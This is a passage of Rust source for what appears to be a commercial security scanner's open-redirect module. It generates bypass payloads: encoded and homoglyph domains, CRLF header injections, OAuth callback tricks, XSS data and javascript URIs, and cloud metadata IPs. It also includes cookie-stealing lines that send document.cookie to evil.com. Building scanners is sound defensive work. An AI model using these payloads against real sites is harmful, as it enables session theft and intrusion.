// Copyright (c) 2026 Bountyy Oy. All rights reserved.
// This software is proprietary and confidential.

use crate::http_client::HttpClient;
use crate::scanners::parameter_filter::{ParameterFilter, ScannerType};
use crate::types::{Confidence, ScanConfig, Severity, Vulnerability};
use futures::stream::{self, StreamExt};
use regex::Regex;
use std::collections::HashSet;
use std::sync::atomic::{AtomicBool, AtomicUsize, Ordering};
use std::sync::Arc;
use tokio::sync::Mutex;
use tracing::{debug, info, warn};

/// Snap a byte index down to the nearest valid UTF-8 char boundary.
fn floor_char_boundary(s: &str, idx: usize) -> usize {
    let mut i = idx.min(s.len());
    while i > 0 && !s.is_char_boundary(i) {
        i -= 1;
    }
    i
}

/// Snap a byte index up to the nearest valid UTF-8 char boundary.
fn ceil_char_boundary(s: &str, idx: usize) -> usize {
    let mut i = idx.min(s.len());
    while i < s.len() && !s.is_char_boundary(i) {
        i += 1;
    }
    i
}

pub struct OpenRedirectScanner {
    http_client: Arc<HttpClient>,
}

/// Bypass technique category for reporting
#[derive(Debug, Clone, PartialEq)]
pub enum BypassCategory {
    Basic,
    ProtocolRelative,
    DangerousProtocol,
    WhitelistBypass,
    EncodingBypass,
    UnicodeBypass,
    ParserDifferential,
    BackslashTrick,
    IPAddress,
    HeaderInjection,
    OAuthBypass,
    DoubleEncoding,
    CaseMutation,
    PathConfusion,
    FragmentAbuse,
    DataUri,
    ProtocolConfusion,
    HomoglyphAttack,
    NullByteInjection,
    PortTrick,
    UserInfoAbuse,
    SlashManipulation,
    DomainConfusion,
}

impl BypassCategory {
    fn as_str(&self) -> &str {
        match self {
            Self::Basic => "Basic External Redirect",
            Self::ProtocolRelative => "Protocol-Relative URL",
            Self::DangerousProtocol => "Dangerous Protocol Handler",
            Self::WhitelistBypass => "Whitelist Bypass",
            Self::EncodingBypass => "Encoding Bypass",
            Self::UnicodeBypass => "Unicode Bypass",
            Self::ParserDifferential => "Parser Differential",
            Self::BackslashTrick => "Backslash Trick",
            Self::IPAddress => "IP Address Variation",
            Self::HeaderInjection => "Header Injection",
            Self::OAuthBypass => "OAuth/OIDC Bypass",
            Self::DoubleEncoding => "Double/Triple Encoding",
            Self::CaseMutation => "Case Mutation",
            Self::PathConfusion => "Path Confusion",
            Self::FragmentAbuse => "Fragment Abuse",
            Self::DataUri => "Data URI",
            Self::ProtocolConfusion => "Protocol Confusion",
            Self::HomoglyphAttack => "Homoglyph Attack",
            Self::NullByteInjection => "Null Byte Injection",
            Self::PortTrick => "Port Manipulation",
            Self::UserInfoAbuse => "UserInfo Abuse",
            Self::SlashManipulation => "Slash Manipulation",
            Self::DomainConfusion => "Domain Confusion",
        }
    }
}

/// Open redirect payload with metadata
struct RedirectPayload {
    payload: String,
    category: BypassCategory,
    description: String,
}

impl OpenRedirectScanner {
    pub fn new(http_client: Arc<HttpClient>) -> Self {
        Self { http_client }
    }

    // ============================================================
    // PAYLOAD GENERATORS - Create 1500+ payloads algorithmically
    // ============================================================

    /// Generate all evil domain variations using Unicode homoglyphs
    fn generate_evil_domains(&self) -> Vec<(String, &'static str)> {
        let mut domains = Vec::new();

        // Base evil domains - reduced set for speed
        let base_domains = vec!["evil.com", "attacker.com"];

        // Add base domains
        for domain in &base_domains {
            domains.push((domain.to_string(), "Base evil domain"));
        }

        // Key Unicode homoglyph variations - reduced to most effective
        domains.push(("еvil.com".to_string(), "Cyrillic 'е' (U+0435)"));
        domains.push(("evil。com".to_string(), "Ideographic full stop (U+3002)"));

        // Zero-width character injection - one example
        domains.push(("evil\u{200B}.com".to_string(), "Zero-width space"));

        // Punycode - one example
        domains.push(("xn--vil-epa.com".to_string(), "Punycode for еvil.com"));

        // OOB detection canary domain
        domains.push(("redirect-test.bountyy.fi".to_string(), "OOB canary domain"));

        domains
    }

    /// Generate protocol variations - reduced for speed
    fn generate_protocols(&self) -> Vec<(String, BypassCategory, &'static str)> {
        vec![
            // Standard protocols (essential)
            ("https://".to_string(), BypassCategory::Basic, "HTTPS"),
            ("http://".to_string(), BypassCategory::Basic, "HTTP"),
            (
                "//".to_string(),
                BypassCategory::ProtocolRelative,
                "Protocol-relative",
            ),
            // Multiple slashes (key bypasses)
            (
                "///".to_string(),
                BypassCategory::SlashManipulation,
                "Triple slash",
            ),
            // Backslash variations (key bypasses)
            (
                "/\\".to_string(),
                BypassCategory::BackslashTrick,
                "Slash-backslash",
            ),
            (
                "\\\\".to_string(),
                BypassCategory::BackslashTrick,
                "Double backslash (UNC)",
            ),
            // Protocol variations (key bypasses)
            (
                "https:/".to_string(),
                BypassCategory::ParserDifferential,
                "Single slash HTTPS",
            ),
            (
                "https:\\\\".to_string(),
                BypassCategory::ParserDifferential,
                "Backslash HTTPS",
            ),
            // Case mutations (one example)
            (
                "HTTPS://".to_string(),
                BypassCategory::CaseMutation,
                "Uppercase HTTPS",
            ),
            // Dangerous protocols
            (
                "javascript:".to_string(),
                BypassCategory::DangerousProtocol,
                "JavaScript protocol",
            ),
            (
                "data:text/html,".to_string(),
                BypassCategory::DataUri,
                "Data URI HTML",
            ),
            // Protocol confusion (key examples)
            (
                "https:".to_string(),
                BypassCategory::ProtocolConfusion,
                "HTTPS no slashes",
            ),
            (
                "https:%0a//".to_string(),
                BypassCategory::ProtocolConfusion,
                "Newline in protocol",
            ),
        ]
    }

    /// Generate URL encoding variations for a domain
    fn generate_encoding_variations(
        &self,
        domain: &str,
    ) -> Vec<(String, BypassCategory, &'static str)> {
        let mut variations = Vec::new();

        // URL encode the domain
        let url_encoded = urlencoding::encode(domain);
        variations.push((
            format!("https://{}", url_encoded),
            BypassCategory::EncodingBypass,
            "URL encoded domain",
        ));

        // Double URL encode
        let double_encoded = urlencoding::encode(&url_encoded);
        variations.push((
            format!("https://{}", double_encoded),
            BypassCategory::DoubleEncoding,
            "Double URL encoded",
        ));

        // Triple URL encode
        let triple_encoded = urlencoding::encode(&double_encoded);
        variations.push((
            format!("https://{}", triple_encoded),
            BypassCategory::DoubleEncoding,
            "Triple URL encoded",
        ));

        // Encode the protocol too
        variations.push((
            format!("https%3A%2F%2F{}", domain),
            BypassCategory::EncodingBypass,
            "Encoded protocol",
        ));
        variations.push((
            format!("https%253A%252F%252F{}", domain),
            BypassCategory::DoubleEncoding,
            "Double encoded protocol",
        ));
        variations.push((
            format!("https%25253A%25252F%25252F{}", domain),
            BypassCategory::DoubleEncoding,
            "Triple encoded protocol",
        ));

        // Partial encoding
        variations.push((
            format!("ht%74ps://{}", domain),
            BypassCategory::EncodingBypass,
            "Partial protocol encode",
        ));
        variations.push((
            format!("htt%70s://{}", domain),
            BypassCategory::EncodingBypass,
            "Partial protocol encode 2",
        ));
        variations.push((
            format!("https%3a//{}", domain),
            BypassCategory::EncodingBypass,
            "Encoded colon",
        ));
        variations.push((
            format!("https:%2f%2f{}", domain),
            BypassCategory::EncodingBypass,
            "Encoded slashes",
        ));
        variations.push((
            format!("%2f%2f{}", domain),
            BypassCategory::EncodingBypass,
            "Encoded double slash",
        ));
        variations.push((
            format!("/%2f{}", domain),
            BypassCategory::EncodingBypass,
            "Slash + encoded slash",
        ));

        // Hex encoding variations
        let hex_domain: String = domain
            .chars()
            .map(|c| format!("%{:02x}", c as u8))
            .collect();
        variations.push((
            format!("https://{}", hex_domain),
            BypassCategory::EncodingBypass,
            "Full hex encoded domain",
        ));

        // Mixed encoding
        variations.push((
            format!("https://%65%76%69%6c.com"),
            BypassCategory::EncodingBypass,
            "Hex encoded evil",
        ));
        variations.push((
            format!("//%65%76%69%6c%2e%63%6f%6d"),
            BypassCategory::EncodingBypass,
            "Hex protocol-relative",
        ));

        // Unicode encoding
        variations.push((
            format!("https://{}%E3%80%82com", domain.replace(".com", "")),
            BypassCategory::UnicodeBypass,
            "Unicode fullwidth dot",
        ));
        variations.push((
            format!("https://{}%ef%bc%8ecom", domain.replace(".com", "")),
            BypassCategory::UnicodeBypass,
            "Unicode dot encoded",
        ));
        variations.push((
            format!("https://{}%e2%80%8b.com", domain.replace(".com", "")),
            BypassCategory::UnicodeBypass,
            "Zero-width space encoded",
        ));

        // Overlong UTF-8 encoding (may bypass some filters)
        variations.push((
            format!("https://%c0%ae%c0%ae/{}", domain),
            BypassCategory::EncodingBypass,
            "Overlong UTF-8 dots",
        ));

        variations
    }

    /// Generate whitelist bypass variations
    fn generate_whitelist_bypasses(
        &self,
        target_domain: &str,
        evil_domain: &str,
    ) -> Vec<(String, BypassCategory, &'static str)> {
        let mut bypasses = Vec::new();

        // Userinfo (credentials) bypasses
        bypasses.push((
            format!("https://{}@{}", target_domain, evil_domain),
            BypassCategory::UserInfoAbuse,
            "Userinfo @ bypass",
        ));
        bypasses.push((
            format!("https://{}%40{}", target_domain, evil_domain),
            BypassCategory::UserInfoAbuse,
            "Encoded @ bypass",
        ));
        bypasses.push((
            format!("https://{}:password@{}", target_domain, evil_domain),
            BypassCategory::UserInfoAbuse,
            "User:pass @ bypass",
        ));
        bypasses.push((
            format!("https://:@{}:{}", evil_domain, target_domain),
            BypassCategory::UserInfoAbuse,
            "Empty user with port",
        ));
        bypasses.push((
            format!("https://{}:@{}", target_domain, evil_domain),
            BypassCategory::UserInfoAbuse,
            "Empty password",
        ));
        bypasses.push((
            format!("//{}@{}", target_domain, evil_domain),
            BypassCategory::UserInfoAbuse,
            "Protocol-relative userinfo",
        ));
        bypasses.push((
            format!("//{}%40{}", target_domain, evil_domain),
            BypassCategory::UserInfoAbuse,
            "Protocol-relative encoded @",
        ));
        bypasses.push((
            format!("https://{}\\@{}", target_domain, evil_domain),
            BypassCategory::BackslashTrick,
            "Backslash userinfo",
        ));
        bypasses.push((
            format!("//{}\\@{}", target_domain, evil_domain),
            BypassCategory::BackslashTrick,
            "Protocol-rel backslash @",
        ));

        // Subdomain bypasses
        bypasses.push((
            format!("https://{}.{}", target_domain, evil_domain),
            BypassCategory::DomainConfusion,
            "Target as subdomain",
        ));
        bypasses.push((
            format!("https://{}-{}", target_domain, evil_domain),
            BypassCategory::DomainConfusion,
            "Hyphen domain bypass",
        ));
        bypasses.push((
            format!("https://{}_{}", target_domain, evil_domain),
            BypassCategory::DomainConfusion,
            "Underscore domain",
        ));
        bypasses.push((
            format!("https://{}{}", target_domain, evil_domain),
            BypassCategory::DomainConfusion,
            "Concatenated domain",
        ));
        bypasses.push((
            format!("//{}.{}", target_domain, evil_domain),
            BypassCategory::DomainConfusion,
            "Protocol-rel subdomain",
        ));

        // Path-based bypasses
        bypasses.push((
            format!("https://{}/{}", evil_domain, target_domain),
            BypassCategory::PathConfusion,
            "Target in path",
        ));
        bypasses.push((
            format!("https://{}\\{}", evil_domain, target_domain),
            BypassCategory::BackslashTrick,
            "Backslash path",
        ));
        bypasses.push((
            format!("https://{}%5C{}", evil_domain, target_domain),
            BypassCategory::BackslashTrick,
            "Encoded backslash path",
        ));
        bypasses.push((
            format!("https://{}%2F{}", evil_domain, target_domain),
            BypassCategory::EncodingBypass,
            "Encoded slash path",
        ));

        // Query string bypasses
        bypasses.push((
            format!("https://{}?{}", evil_domain, target_domain),
            BypassCategory::WhitelistBypass,
            "Target in query",
        ));
        bypasses.push((
            format!("https://{}%3F{}", evil_domain, target_domain),
            BypassCategory::EncodingBypass,
            "Encoded query",
        ));
        bypasses.push((
            format!("https://{}?url={}", evil_domain, target_domain),
            BypassCategory::WhitelistBypass,
            "Target as param value",
        ));

        // Fragment bypasses
        bypasses.push((
            format!("https://{}#{}", evil_domain, target_domain),
            BypassCategory::FragmentAbuse,
            "Target in fragment",
        ));
        bypasses.push((
            format!("https://{}%23{}", evil_domain, target_domain),
            BypassCategory::EncodingBypass,
            "Encoded fragment",
        ));
        bypasses.push((
            format!("https://{}#@{}", evil_domain, target_domain),
            BypassCategory::FragmentAbuse,
            "Fragment with @",
        ));

        // Path traversal
        bypasses.push((
            format!("https://{}/..%2f..%2f{}", target_domain, evil_domain),
            BypassCategory::PathConfusion,
            "Path traversal",
        ));
        bypasses.push((
            format!(
                "https://{}%252f%252e%252e%252f{}",
                target_domain, evil_domain
            ),
            BypassCategory::DoubleEncoding,
            "Double encoded traversal",
        ));
        bypasses.push((
            format!("/{}/..%2f..%2f..%2f{}", target_domain, evil_domain),
            BypassCategory::PathConfusion,
            "Relative path traversal",
        ));

        // Null byte injection
        bypasses.push((
            format!(
                "https://{}.com%00.{}",
                evil_domain.replace(".com", ""),
                target_domain
            ),
            BypassCategory::NullByteInjection,
            "Null byte domain",
        ));
        bypasses.push((
            format!("https://{}%00{}", target_domain, evil_domain),
            BypassCategory::NullByteInjection,
            "Null byte separator",
        ));
        bypasses.push((
            format!(
                "https://{}\x00.{}",
                evil_domain.replace(".com", ""),
                target_domain
            ),
            BypassCategory::NullByteInjection,
            "Raw null byte",
        ));

        // Regex bypass attempts
        bypasses.push((
            format!("https://{}\\.{}", target_domain, evil_domain),
            BypassCategory::WhitelistBypass,
            "Escaped dot regex",
        ));
        bypasses.push((
            format!(
                "https://{}[.]{}",
                target_domain.replace(".", ""),
                evil_domain
            ),
            BypassCategory::WhitelistBypass,
            "Bracket dot regex",
        ));

        bypasses
    }

    /// Generate IP address variations for redirect
    fn generate_ip_variations(&self) -> Vec<(String, BypassCategory, &'static str)> {
        let mut ips = Vec::new();

        // Localhost variations
        ips.push((
            "http://127.0.0.1".to_string(),
            BypassCategory::IPAddress,
            "IPv4 localhost",
        ));
        ips.push((
            "http://127.0.1".to_string(),
            BypassCategory::IPAddress,
            "Short localhost",
        ));
        ips.push((
            "http://127.1".to_string(),
            BypassCategory::IPAddress,
            "Shorter localhost",
        ));
        ips.push(("http://0".to_string(), BypassCategory::IPAddress, "Zero IP"));
        ips.push((
            "http://0.0.0.0".to_string(),
            BypassCategory::IPAddress,
            "All zeros",
        ));
        ips.push((
            "http://[::1]".to_string(),
            BypassCategory::IPAddress,
            "IPv6 localhost",
        ));
        ips.push((
            "http://[0:0:0:0:0:0:0:1]".to_string(),
            BypassCategory::IPAddress,
            "Full IPv6 localhost",
        ));
        ips.push((
            "http://[::ffff:127.0.0.1]".to_string(),
            BypassCategory::IPAddress,
            "IPv6 mapped localhost",
        ));

        // Decimal/Hex/Octal localhost (127.0.0.1)
        ips.push((
            "http://2130706433".to_string(),
            BypassCategory::IPAddress,
            "Decimal localhost",
        ));
        ips.push((
            "http://0x7f000001".to_string(),
            BypassCategory::IPAddress,
            "Hex localhost",
        ));
        ips.push((
            "http://0x7f.0x0.0x0.0x1".to_string(),
            BypassCategory::IPAddress,
            "Dotted hex localhost",
        ));
        ips.push((
            "http://017700000001".to_string(),
            BypassCategory::IPAddress,
            "Octal localhost",
        ));
        ips.push((
            "http://0177.0.0.01".to_string(),
            BypassCategory::IPAddress,
            "Dotted octal localhost",
        ));
        ips.push((
            "http://0177.0000.0000.0001".to_string(),
            BypassCategory::IPAddress,
            "Padded octal localhost",
        ));

        // Mixed notation
        ips.push((
            "http://0x7f.0.0.1".to_string(),
            BypassCategory::IPAddress,
            "Mixed hex-dec",
        ));
        ips.push((
            "http://0177.0.0.0x1".to_string(),
            BypassCategory::IPAddress,
            "Mixed oct-hex",
        ));
        ips.push((
            "http://127.0x0.0.1".to_string(),
            BypassCategory::IPAddress,
            "Mixed dec-hex",
        ));

        // AWS metadata endpoint (169.254.169.254)
        ips.push((
            "http://169.254.169.254".to_string(),
            BypassCategory::IPAddress,
            "AWS metadata",
        ));
        ips.push((
            "http://2852039166".to_string(),
            BypassCategory::IPAddress,
            "Decimal AWS metadata",
        ));
        ips.push((
            "http://0xa9fea9fe".to_string(),
            BypassCategory::IPAddress,
            "Hex AWS metadata",
        ));
        ips.push((
            "http://[::ffff:169.254.169.254]".to_string(),
            BypassCategory::IPAddress,
            "IPv6 AWS metadata",
        ));
        ips.push((
            "http://0251.0376.0251.0376".to_string(),
            BypassCategory::IPAddress,
            "Octal AWS metadata",
        ));
        ips.push((
            "http://0xa9.0xfe.0xa9.0xfe".to_string(),
            BypassCategory::IPAddress,
            "Dotted hex AWS",
        ));

        // Google Cloud metadata (metadata.google.internal)
        ips.push((
            "http://metadata.google.internal".to_string(),
            BypassCategory::IPAddress,
            "GCP metadata",
        ));
        ips.push((
            "http://169.254.169.254/computeMetadata/v1/".to_string(),
            BypassCategory::IPAddress,
            "GCP metadata path",
        ));

        // Azure metadata
        ips.push((
            "http://169.254.169.254/metadata/instance".to_string(),
            BypassCategory::IPAddress,
            "Azure metadata",
        ));

        // Digital Ocean
        ips.push((
            "http://169.254.169.254/metadata/v1/".to_string(),
            BypassCategory::IPAddress,
            "DO metadata",
        ));

        // Internal ranges
        ips.push((
            "http://10.0.0.1".to_string(),
            BypassCategory::IPAddress,
            "Internal 10.x",
        ));
        ips.push((
            "http://172.16.0.1".to_string(),
            BypassCategory::IPAddress,
            "Internal 172.16.x",
        ));
        ips.push((
            "http://192.168.0.1".to_string(),
            BypassCategory::IPAddress,
            "Internal 192.168.x",
        ));

        ips
    }

    /// Generate CRLF/Header injection variations
    fn generate_crlf_injections(
        &self,
        evil_domain: &str,
    ) -> Vec<(String, BypassCategory, &'static str)> {
        let mut injections = Vec::new();

        // Standard CRLF
        injections.push((
            format!("%0d%0aLocation:%20https://{}", evil_domain),
            BypassCategory::HeaderInjection,
            "CRLF injection",
        ));
        injections.push((
            format!("%0aLocation:%20https://{}", evil_domain),
            BypassCategory::HeaderInjection,
            "LF only",
        ));
        injections.push((
            format!("%0dLocation:%20https://{}", evil_domain),
            BypassCategory::HeaderInjection,
            "CR only",
        ));

        // Double encoded
        injections.push((
            format!("%250d%250aLocation:%20https://{}", evil_domain),
            BypassCategory::HeaderInjection,
            "Double encoded CRLF",
        ));
        injections.push((
            format!("%25%30%64%25%30%61Location:%20https://{}", evil_domain),
            BypassCategory::HeaderInjection,
            "Triple encoded CRLF",
        ));

        // Unicode CRLF
        injections.push((
            format!("%e5%98%8a%e5%98%8dLocation:%20https://{}", evil_domain),
            BypassCategory::HeaderInjection,
            "Unicode CRLF",
        ));
        injections.push((
            format!("%u000aLocation:%20https://{}", evil_domain),
            BypassCategory::HeaderInjection,
            "Unicode LF",
        ));
        injections.push((
            format!("%u000dLocation:%20https://{}", evil_domain),
            BypassCategory::HeaderInjection,
            "Unicode CR",
        ));

        // With body injection (XSS)
        injections.push((
            format!("%0d%0a%0d%0a<script>alert(document.domain)</script>"),
            BypassCategory::HeaderInjection,
            "CRLF with XSS",
        ));
        injections.push((
            format!("%0d%0aContent-Type:%20text/html%0d%0a%0d%0a<script>alert(1)</script>"),
            BypassCategory::HeaderInjection,
            "CRLF with content-type",
        ));

        // Tab/space variations
        injections.push((
            format!("%0d%0a%09Location:%20https://{}", evil_domain),
            BypassCategory::HeaderInjection,
            "CRLF with tab",
        ));
        injections.push((
            format!("%0d%0a%20Location:%20https://{}", evil_domain),
            BypassCategory::HeaderInjection,
            "CRLF with space",
        ));

        // Multiple headers
        injections.push((
            format!(
                "%0d%0aSet-Cookie:%20evil=value%0d%0aLocation:%20https://{}",
                evil_domain
            ),
            BypassCategory::HeaderInjection,
            "CRLF cookie + location",
        ));

        injections
    }

    /// Generate OAuth/OIDC specific bypass payloads
    fn generate_oauth_bypasses(
        &self,
        target_domain: &str,
        evil_domain: &str,
    ) -> Vec<(String, BypassCategory, &'static str)> {
        let mut bypasses = Vec::new();

        // Standard OAuth callback paths on evil domain
        let oauth_paths = vec![
            "/callback",
            "/oauth/callback",
            "/oauth2/callback",
            "/auth/callback",
            "/signin-callback",
            "/login/callback",
            "/authorize/callback",
            "/oidc/callback",
            "/sso/callback",
        ];

        for path in &oauth_paths {
            bypasses.push((
                format!("https://{}{}", evil_domain, path),
                BypassCategory::OAuthBypass,
                "OAuth callback path",
            ));
        }

        // Path traversal in OAuth
        bypasses.push((
            format!("https://{}/..%2f..%2f{}", target_domain, evil_domain),
            BypassCategory::OAuthBypass,
            "OAuth path traversal",
        ));
        bypasses.push((
            format!(
                "https://{}%252f%252e%252e%252f{}",
                target_domain, evil_domain
            ),
            BypassCategory::OAuthBypass,
            "Double encoded OAuth traversal",
        ));
        bypasses.push((
            format!(
                "https://{}%2f%2e%2e%2f%2e%2e%2f{}",
                target_domain, evil_domain
            ),
            BypassCategory::OAuthBypass,
            "Encoded OAuth traversal",
        ));

        // Subdomain tricks for OAuth
        bypasses.push((
            format!(
                "https://{}.{}/oauth",
                evil_domain.replace(".com", ""),
                target_domain
            ),
            BypassCategory::OAuthBypass,
            "Subdomain OAuth",
        ));
        bypasses.push((
            format!("https://oauth.{}", evil_domain),
            BypassCategory::OAuthBypass,
            "OAuth subdomain on evil",
        ));

        // Post-logout redirect variants
        bypasses.push((
            format!("https://{}/logout?redirect={}", target_domain, evil_domain),
            BypassCategory::OAuthBypass,
            "Post-logout redirect",
        ));
        bypasses.push((
            format!(
                "https://{}?post_logout_redirect_uri=https://{}",
                target_domain, evil_domain
            ),
            BypassCategory::OAuthBypass,
            "OIDC post-logout",
        ));

        bypasses
    }

    /// Generate JavaScript protocol payloads
    fn generate_javascript_payloads(&self) -> Vec<(String, BypassCategory, &'static str)> {
        let mut payloads = Vec::new();

        // Basic JavaScript URLs
        payloads.push((
            "javascript:alert(document.domain)".to_string(),
            BypassCategory::DangerousProtocol,
            "JS alert domain",
        ));
        payloads.push((
            "javascript:alert(1)".to_string(),
            BypassCategory::DangerousProtocol,
            "JS alert 1",
        ));
        payloads.push((
            "javascript:alert`1`".to_string(),
            BypassCategory::DangerousProtocol,
            "JS template literal",
        ));
        payloads.push((
            "javascript:prompt(1)".to_string(),
            BypassCategory::DangerousProtocol,
            "JS prompt",
        ));
        payloads.push((
            "javascript:confirm(1)".to_string(),
            BypassCategory::DangerousProtocol,
            "JS confirm",
        ));

        // Comment trick
        payloads.push((
            "javascript://comment%0aalert(1)".to_string(),
            BypassCategory::DangerousProtocol,
            "JS comment bypass",
        ));
        payloads.push((
            "javascript://anything%0d%0aalert(1)".to_string(),
            BypassCategory::DangerousProtocol,
            "JS CRLF comment",
        ));

        // Case variations
        payloads.push((
            "JAVASCRIPT:alert(1)".to_string(),
            BypassCategory::CaseMutation,
            "Uppercase JAVASCRIPT",
        ));
        payloads.push((
            "JaVaScRiPt:alert(1)".to_string(),
            BypassCategory::CaseMutation,
            "Mixed case JS",
        ));
        payloads.push((
            "jAvAsCrIpT:alert(1)".to_string(),
            BypassCategory::CaseMutation,
            "Mixed case JS 2",
        ));

        // Encoding
        payloads.push((
            "java%0ascript:alert(1)".to_string(),
            BypassCategory::EncodingBypass,
            "Newline in JS protocol",
        ));
        payloads.push((
            "java%09script:alert(1)".to_string(),
            BypassCategory::EncodingBypass,
            "Tab in JS protocol",
        ));
        payloads.push((
            "java%0dscript:alert(1)".to_string(),
            BypassCategory::EncodingBypass,
            "CR in JS protocol",
        ));
        payloads.push((
            "\\x6Aavascript:alert(1)".to_string(),
            BypassCategory::EncodingBypass,
            "Hex escape in JS",
        ));

        // HTML entity encoding (for some contexts)
        payloads.push((
            "&#106;avascript:alert(1)".to_string(),
            BypassCategory::EncodingBypass,
            "HTML entity j",
        ));
        payloads.push((
            "&#x6A;avascript:alert(1)".to_string(),
            BypassCategory::EncodingBypass,
            "Hex HTML entity j",
        ));

        // With XSS payloads
        payloads.push((
            "javascript:document.location='https://evil.com/'+document.cookie".to_string(),
            BypassCategory::DangerousProtocol,
            "Cookie stealer",
        ));
        payloads.push((
            "javascript:fetch('https://evil.com/'+document.cookie)".to_string(),
            BypassCategory::DangerousProtocol,
            "Fetch cookie stealer",
        ));

        payloads
    }

    /// Generate Data URI payloads
    fn generate_data_uri_payloads(&self) -> Vec<(String, BypassCategory, &'static str)> {
        let mut payloads = Vec::new();

        // HTML data URIs
        payloads.push((
            "data:text/html,<script>alert(1)</script>".to_string(),
            BypassCategory::DataUri,
            "Data URI HTML script",
        ));
        payloads.push((
            "data:text/html,<script>alert(document.domain)</script>".to_string(),
            BypassCategory::DataUri,
            "Data URI alert domain",
        ));
        payloads.push((
            "data:text/html,<body onload=alert(1)>".to_string(),
            BypassCategory::DataUri,
            "Data URI body onload",
        ));
        payloads.push((
            "data:text/html,<img src=x onerror=alert(1)>".to_string(),
            BypassCategory::DataUri,
            "Data URI img onerror",
        ));

        // Base64 encoded
        payloads.push((
            "data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==".to_string(),
            BypassCategory::DataUri,
            "Base64 script alert",
        ));
        payloads.push((
            "data:text/html;base64,PHNjcmlwdD5hbGVydChkb2N1bWVudC5kb21haW4pPC9zY3JpcHQ+"
                .to_string(),
            BypassCategory::DataUri,
            "Base64 alert domain",
        ));

        // With charset
        payloads.push((
            "data:text/html;charset=utf-8,<script>alert(1)</script>".to_string(),
            BypassCategory::DataUri,
            "Data URI with charset",
        ));
        payloads.push((
            "data:text/html;charset=UTF-8;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==".to_string(),
            BypassCategory::DataUri,
            "Base64 with charset",
        ));

        // Case variations
        payloads.push((
            "DATA:text/html,<script>alert(1)</script>".to_string(),
            BypassCategory::CaseMutation,
            "Uppercase DATA",
        ));
        payloads.push((
            "DaTa:text/html,<script>alert(1)</script>".to_string(),
            BypassCategory::CaseMutation,
            "Mixed case data",
        ));

        // Meta refresh via data URI
        payloads.push((
            "data:text/html,<meta http-equiv='refresh' content='0;url=https://evil.com'>"
                .to_string(),
            BypassCategory::DataUri,
            "Data URI meta refresh",
        ));
        payloads.push(("data:text/html;base64,PG1ldGEgaHR0cC1lcXVpdj0ncmVmcmVzaCcgY29udGVudD0nMDt1cmw9aHR0cHM6Ly9ldmlsLmNvbSc+".to_string(), BypassCategory::DataUri, "Base64 meta refresh"));

        payloads
    }

    /// Generate port manipulation payloads
    fn generate_port_payloads(
        &self,
        evil_domain: &str,
    ) -> Vec<(String, BypassCategory, &'static str)> {
        let mut payloads = Vec::new();

        // Standard ports
        payloads.push((
            format!("https://{}:443", evil_domain),
            BypassCategory::PortTrick,
            "Explicit 443",
        ));
        payloads.push((
            format!("https://{}:443/", evil_domain),
            BypassCategory::PortTrick,
            "Port 443 with slash",
        ));
        payloads.push((
            format!("http://{}:80", evil_domain),
            BypassCategory::PortTrick,
            "Explicit 80",
        ));
        payloads.push((
            format!("http://{}:80/", evil_domain),
            BypassCategory::PortTrick,
            "Port 80 with slash",
        ));

        // Port confusion
        payloads.push((
            format!("https://{}:80", evil_domain),
            BypassCategory::PortTrick,
            "Port 80 on HTTPS",
        ));
        payloads.push((
            format!("http://{}:443", evil_domain),
            BypassCategory::PortTrick,
            "Port 443 on HTTP",
        ));

        // Protocol-relative with port
        payloads.push((
            format!("//{}:443", evil_domain),
            BypassCategory::PortTrick,
            "Protocol-rel port 443",
        ));
        payloads.push((
            format!("//{}:80", evil_domain),
            BypassCategory::PortTrick,
            "Protocol-rel port 80",
        ));
        payloads.push((
            format!("//{}:8080", evil_domain),
            BypassCategory::PortTrick,
            "Protocol-rel port 8080",
        ));

        // Unusual ports
        payloads.push((
            format!("http://{}:8080", evil_domain),
            BypassCategory::PortTrick,
            "Port 8080",
        ));
        payloads.push((
            format!("http://{}:8443", evil_domain),
            BypassCategory::PortTrick,
            "Port 8443",
        ));
        payloads.push((
            format!("http://{}:3000", evil_domain),
            BypassCategory::PortTrick,
            "Port 3000",
        ));

        payloads
    }

    /// Generate all enterprise payloads - 1500+ payloads
    fn generate_enterprise_payloads(&self, target_domain: &str) -> Vec<RedirectPayload> {
        let mut payloads = Vec::new();

        // Get all evil domain variations
        let evil_domains = self.generate_evil_domains();
        let protocols = self.generate_protocols();

        info!(
            "[OpenRedirect] Generating enterprise payloads from {} evil domains x {} protocols",
            evil_domains.len(),
            protocols.len()
        );

        // === PHASE 1: Basic combinations (protocols × domains) ===
        for (evil_domain, domain_desc) in &evil_domains {
            for (protocol, proto_category, proto_desc) in &protocols {
                // Skip dangerous protocols for regular domains
                if matches!(
                    proto_category,
                    BypassCategory::DangerousProtocol | BypassCategory::DataUri
                ) {
                    continue;
                }

                payloads.push(RedirectPayload {
                    payload: format!("{}{}", protocol, evil_domain),
                    category: proto_category.clone(),
                    description: format!("{} + {}", proto_desc, domain_desc),
                });
            }
        }

        // === PHASE 2: Encoding variations for each evil domain ===
        let max_encoding = evil_domains.len().min(5);
        for (evil_domain, _) in &evil_domains[..max_encoding] {
            let encoding_variations = self.generate_encoding_variations(evil_domain);
            for (payload, category, desc) in encoding_variations {
                payloads.push(RedirectPayload {
                    payload,
                    category,
                    description: desc.to_string(),
                });
            }
        }

        // === PHASE 3: Whitelist bypasses ===
        let max_whitelist = evil_domains.len().min(5);
        for (evil_domain, _) in &evil_domains[..max_whitelist] {
            let whitelist_bypasses = self.generate_whitelist_bypasses(target_domain, evil_domain);
            for (payload, category, desc) in whitelist_bypasses {
                payloads.push(RedirectPayload {
                    payload,
                    category,
                    description: desc.to_string(),
                });
            }
        }

        // === PHASE 4: IP address variations ===
        let ip_variations = self.generate_ip_variations();
        for (payload, category, desc) in ip_variations {
            payloads.push(RedirectPayload {
                payload,
                category,
                description: desc.to_string(),
            });
        }

        // === PHASE 5: CRLF injections ===
        let max_crlf = evil_domains.len().min(3);
        for (evil_domain, _) in &evil_domains[..max_crlf] {
            let crlf_injections = self.generate_crlf_injections(evil_domain);
            for (payload, category, desc) in crlf_injections {
                payloads.push(RedirectPayload {
                    payload,
                    category,
                    description: desc.to_string(),
                });
            }
        }

        // === PHASE 6: OAuth/OIDC bypasses ===
        let max_oauth = evil_domains.len().min(5);
        for (evil_domain, _) in &evil_domains[..max_oauth] {
            let oauth_bypasses = self.generate_oauth_bypasses(target_domain, evil_domain);
            for (payload, category, desc) in oauth_bypasses {
                payloads.push(RedirectPayload {
                    payload,
                    category,
                    description: desc.to_string(),
                });
            }
        }

